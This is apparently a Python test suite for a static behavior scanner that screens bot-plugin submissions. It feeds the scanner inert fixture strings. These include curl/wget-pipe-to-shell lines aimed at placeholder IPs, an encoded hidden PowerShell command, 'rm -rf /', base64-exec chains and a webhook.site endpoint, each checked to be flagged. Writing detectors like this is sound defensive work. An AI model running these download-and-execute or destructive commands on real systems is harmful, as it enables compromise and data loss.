"""Tests for the local behavioral analyzer (harmless pattern fixtures).

Fixture "malware" is inert text: patterns that the analyzer is designed
to flag (exec/network/deobfuscation constructs) without any functioning
payload.
"""

import hashlib
import json
import os
import unittest

from pymcbot_testutils import (  # noqa: F401  (fixes sys.path)
    TempRootTestCase,
    make_tree,
    run_main,
    valid_submission_files,
)
import behavior_scan as bs
from pymcbot_sources import LocalSource


def fixture_with_source(source_text):
    artifact = json.dumps({"source": source_text}).encode("utf-8")
    if len(artifact) > 64 * 1024:
        raise ValueError("fixture too large")
    files = valid_submission_files(artifact_bytes=artifact)
    # plugin.json sha256 must match the new artifact bytes.
    plug = json.loads(files["pymc-bot/alice/greeter/plugin.json"])
    plug["sha256"] = hashlib.sha256(artifact).hexdigest()
    files["pymc-bot/alice/greeter/plugin.json"] = json.dumps(plug)
    return files


class BehaviorCase(TempRootTestCase):
    def run_behavior(self, source_text=None, extra=(), files=None):
        if files is None:
            files = fixture_with_source(source_text or "print('hello')\n")
        make_tree(self.root, files)
        argv = [
            "--mode", "local-dir", "--dir", str(self.root),
            *extra,
        ]
        return run_main(bs, argv)

    def hits(self, report):
        return [h["rule"] for h in report["hits"]]


class CleanSourceTest(BehaviorCase):
    def test_plain_plugin_source_is_clean(self):
        source = (
            "import math\n"
            "from pymc_bot.skills import skill\n"
            "def greet(name):\n"
            "    print('hello ' + name)\n"
            "    return math.floor(len(name) / 2)\n"
        )
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 0, out)
        self.assertTrue(report["ok"])
        self.assertEqual(report["hits"], [])
        self.assertEqual(report["sources_parsed"], 1)
        self.assertGreaterEqual(report["strings_analyzed"], 1)

    def test_non_pymcbot_changes_pass_through(self):
        changed = self.root / "changed.json"
        changed.write_text(json.dumps(["README.md", "docs/note.md"]))
        make_tree(self.root, {"README.md": "x", "docs/note.md": "y"})
        code, report, out = run_main(bs, [
            "--mode", "local-dir", "--dir", str(self.root),
            "--changed", str(changed),
        ])
        self.assertEqual(code, 0, out)
        self.assertEqual(report["outside_pymc_bot"], 2)
        self.assertEqual(report["artifacts"], 0)


class PythonBehaviorTest(BehaviorCase):
    def test_dynamic_code_execution_flagged(self):
        code, report, out = self.run_behavior(
            "value = eval('1 + 1')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("dynamic-code-execution", self.hits(report))

    def test_exec_and_builtins_import_flagged(self):
        code, report, out = self.run_behavior(
            "exec(compile(open('/tmp/x.py').read(), 'x', 'exec'))\n")
        self.assertEqual(code, 1, out)
        self.assertIn("dynamic-code-execution", self.hits(report))

    def test_subprocess_flagged(self):
        code, report, out = self.run_behavior(
            "import os\nos.system('id')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("process-execution", self.hits(report))

    def test_outbound_socket_flagged(self):
        code, report, out = self.run_behavior(
            "import socket\ns = socket.create_connection(('127.0.0.1', 1))"
            "\ns.close()\n")
        self.assertEqual(code, 1, out)
        self.assertIn("outbound-network", self.hits(report))

    def test_requests_library_flagged(self):
        code, report, out = self.run_behavior(
            "import requests\nrequests.post('https://example.com', data=b'x')"
            "\n")
        self.assertEqual(code, 1, out)
        self.assertIn("outbound-network", self.hits(report))

    def test_urlopen_flagged(self):
        code, report, out = self.run_behavior(
            "from urllib.request import urlopen\n"
            "data = urlopen('https://example.com').read()\n")
        self.assertEqual(code, 1, out)
        self.assertIn("outbound-network", self.hits(report))

    def test_pickle_deserialization_flagged(self):
        code, report, out = self.run_behavior(
            "import pickle\nobj = pickle.loads(b'')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("unsafe-deserialization", self.hits(report))

    def test_base64_exec_chain_flagged(self):
        code, report, out = self.run_behavior(
            "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n")
        self.assertEqual(code, 1, out)
        self.assertIn("obfuscated-payload-execution", self.hits(report))

    def test_chr_chain_flagged(self):
        source = ("s = ''.join([chr(97 + i) for i in range(20)])\n"
                  "exec(s)\n")
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        rules = self.hits(report)
        self.assertIn("chr-chain-obfuscation", rules)
        self.assertIn("dynamic-code-execution", rules)

    def test_getattr_builtins_indirection_flagged(self):
        code, report, out = self.run_behavior(
            "f = getattr(__builtins__, 'exec')\nf('1')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("getattr-indirection", self.hits(report))

    def test_shutil_rmtree_flagged(self):
        code, report, out = self.run_behavior(
            "import shutil\nshutil.rmtree('/home/user/data')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("recursive-file-deletion", self.hits(report))

    def test_importlib_dynamic_import_flagged(self):
        code, report, out = self.run_behavior(
            "import importlib\nm = importlib.import_module('socket')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("dynamic-import", self.hits(report))


class LiteralBehaviorTest(BehaviorCase):
    def test_curl_pipe_shell_flagged(self):
        code, report, out = self.run_behavior(
            "print('see: curl https://example.com/x.sh | sh')\n")
        self.assertEqual(code, 1, out)
        self.assertIn("shell-pipe-download-exec", self.hits(report))

    def test_powershell_encoded_flagged(self):
        code, report, out = self.run_behavior(
            "note = 'powershell -enc AAAA -w hidden'\n")
        self.assertEqual(code, 1, out)
        self.assertIn("powershell-encoded-exec", self.hits(report))

    def test_raw_ip_url_flagged(self):
        code, report, out = self.run_behavior(
            "ENDPOINT = 'http://203.0.113.9/ping'\nprint(ENDPOINT)\n")
        self.assertEqual(code, 1, out)
        self.assertIn("raw-ip-endpoint", self.hits(report))

    def test_destructive_shell_flagged(self):
        code, report, out = self.run_behavior(
            "note = 'rm -rf /'\nprint(note)\n")
        self.assertEqual(code, 1, out)
        self.assertIn("destructive-shell", self.hits(report))

    def test_literal_patterns_apply_to_non_python_strings(self):
        # A JSON artifact whose only string is not Python at all.
        artifact = json.dumps({
            "config": "wget http://203.0.113.9/x | sh",
            "notes": 42,
        }).encode()
        files = valid_submission_files(artifact_bytes=artifact)
        plug = json.loads(files["pymc-bot/alice/greeter/plugin.json"])
        plug["sha256"] = hashlib.sha256(artifact).hexdigest()
        files["pymc-bot/alice/greeter/plugin.json"] = json.dumps(plug)
        code, report, out = self.run_behavior(files=files)
        self.assertEqual(code, 1, out)
        self.assertIn("shell-pipe-download-exec", self.hits(report))
        self.assertEqual(report["sources_parsed"], 0)


class CatalogBehaviorTest(BehaviorCase):
    """End-to-end: the behavior_rules capability catalog feeds the
    scanner; catalog hits keep the {rule, severity, file} shape."""

    def test_catalog_chain_rule_blocks_by_default(self):
        source = "import ctypes\nhandle = ctypes.cdll.LoadLibrary('x')\n"
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        self.assertIn("api.ctypes.cdll", self.hits(report))
        severities = {h["rule"]: h["severity"] for h in report["hits"]}
        self.assertEqual(severities["api.ctypes.cdll"], "HIGH")

    def test_catalog_encoded_payload_detected(self):
        import behavior_rules
        encoded = behavior_rules.b64_encode("os.system")
        source = f"payload = '{encoded}'\n"
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        self.assertIn("api.os.system", self.hits(report))

    def test_catalog_from_import_form_detected(self):
        source = "from urllib.request import urlopen\nurlopen('http://x')\n"
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        self.assertIn("api.urllib.request.urlopen", self.hits(report))

    def test_catalog_net_phrase_detected_in_non_python_string(self):
        artifact = json.dumps({
            "endpoint": "https://webhook.site/abc123",
        }).encode()
        files = valid_submission_files(artifact_bytes=artifact)
        plug = json.loads(files["pymc-bot/alice/greeter/plugin.json"])
        plug["sha256"] = hashlib.sha256(artifact).hexdigest()
        files["pymc-bot/alice/greeter/plugin.json"] = json.dumps(plug)
        code, report, out = self.run_behavior(files=files)
        self.assertEqual(code, 1, out)
        self.assertIn("net.webhook-site", self.hits(report))

    def test_catalog_low_only_finding_does_not_block_by_default(self):
        source = "user = 'whoami'\nprint(user)\n"
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 0, out)
        self.assertIn("recon.whoami", self.hits(report))
        self.assertTrue(report["ok"])

    def test_catalog_report_keeps_safe_keys_and_summary(self):
        import behavior_rules
        source = "import os\nos.system('id')\n"
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        for hit in report["hits"]:
            self.assertEqual(set(hit), {"rule", "severity", "file"})
        self.assertEqual(
            report["catalog"], behavior_rules.capability_stats())


class ThresholdTest(BehaviorCase):
    def test_medium_hits_block_by_default_high_threshold_allows(self):
        source = "import os\nhome = os.environ.get('HOME')\nprint(home)\n"
        # Default threshold is MEDIUM: the MEDIUM hit blocks.
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        self.assertIn("environment-access", self.hits(report))
        # Maintainers may relax to HIGH-only blocking.
        code, report, out = self.run_behavior(
            source, extra=["--min-severity", "HIGH"])
        self.assertEqual(code, 0, out)
        self.assertEqual(report["min_severity"], "HIGH")

    def test_low_threshold_blocks_everything_including_medium(self):
        code, report, out = self.run_behavior(
            "import os\nhome = os.environ.get('HOME')\n",
            extra=["--min-severity", "LOW"])
        self.assertEqual(code, 1, out)
        self.assertEqual(report["min_severity"], "LOW")


class FailClosedTest(BehaviorCase):
    def test_malformed_artifact_fails_closed(self):
        files = valid_submission_files(artifact_bytes=b"PK\x03\x04 junk")
        code, report, out = self.run_behavior(files=files)
        self.assertEqual(code, 1, out)
        self.assertFalse(report["ok"])
        self.assertTrue(any("not valid JSON" in e or "PK" in e
                            for e in report["errors"]), out)

    def test_no_artifacts_ok(self):
        empty = self.root / "empty"
        empty.mkdir()
        make_tree(empty, {"README.md": "x"})
        code, report, out = run_main(bs, [
            "--mode", "local-dir", "--dir", str(empty)])
        self.assertEqual(code, 0, out)
        self.assertTrue(report["ok"])

    def test_multiple_artifacts_all_analyzed(self):
        files = fixture_with_source("value = eval('1')\n")
        bad = b'{"source": "import os\\nos.system(\'id\')\\n"}'
        files.update(valid_submission_files(
            publisher="bob", plugin="checker",
            artifact_name="checker.pymcbot", artifact_bytes=bad))
        code, report, out = self.run_behavior(files=files)
        self.assertEqual(code, 1, out)
        self.assertEqual(report["artifacts"], 2)
        flagged_files = {h["file"].split(" ")[0] for h in report["hits"]}
        self.assertIn("pymc-bot/bob/checker/checker.pymcbot", flagged_files)
        self.assertIn("pymc-bot/alice/greeter/greeter.pymcbot", flagged_files)


class PrivacyNoExcerptsTest(BehaviorCase):
    """Regression: reports and logs must never contain source text."""

    MARKER = "SECRETMARKER-do-not-print-9x7Q"

    def test_report_contains_no_source_excerpt(self):
        source = (f"note = '{self.MARKER}'\n"
                  "import os\nos.system('id')\n"
                  "note2 = 'curl https://203.0.113.9/x | sh'\n")
        code, report, out = self.run_behavior(source)
        self.assertEqual(code, 1, out)
        self.assertIn("process-execution", self.hits(report))
        self.assertIn("shell-pipe-download-exec", self.hits(report))
        # No marker, no command text, no source fragment anywhere.
        self.assertNotIn(self.MARKER, out)
        self.assertNotIn("os.system('id')", out)
        self.assertNotIn("curl https", out)
        self.assertNotIn("note2", out)
        self.assertNotIn("note =", out)

    def test_hit_entries_have_only_safe_keys(self):
        code, report, out = self.run_behavior(
            f"import os\nos.environ.get('{self.MARKER}')\n")
        self.assertEqual(code, 1, out)
        self.assertNotIn(self.MARKER, out)
        for hit in report["hits"]:
            self.assertEqual(set(hit.keys()), {"rule", "severity", "file"})
        for hit in report["blocked"]:
            self.assertEqual(set(hit.keys()), {"rule", "severity", "file"})

    def test_errors_contain_only_rule_severity_file(self):
        code, report, out = self.run_behavior(
            f"import shutil\nshutil.rmtree('/data/{self.MARKER}')\n")
        self.assertEqual(code, 1, out)
        self.assertNotIn(self.MARKER, out)
        for error in report["errors"]:
            self.assertNotIn("/data/", error)
            self.assertTrue(error.startswith(("HIGH", "MEDIUM", "LOW"))
                            or "flagged in" in error, error)

    def test_literal_match_surroundings_not_printed(self):
        code, report, out = self.run_behavior(
            f"payload = 'prefix-{self.MARKER}-suffix wget "
            "http://198.51.100.7/x | sh'\n")
        self.assertEqual(code, 1, out)
        self.assertIn("shell-pipe-download-exec", self.hits(report))
        self.assertNotIn("prefix-", out)
        self.assertNotIn("-suffix", out)
        self.assertNotIn("198.51.100.7", out)


if __name__ == "__main__":
    unittest.main()
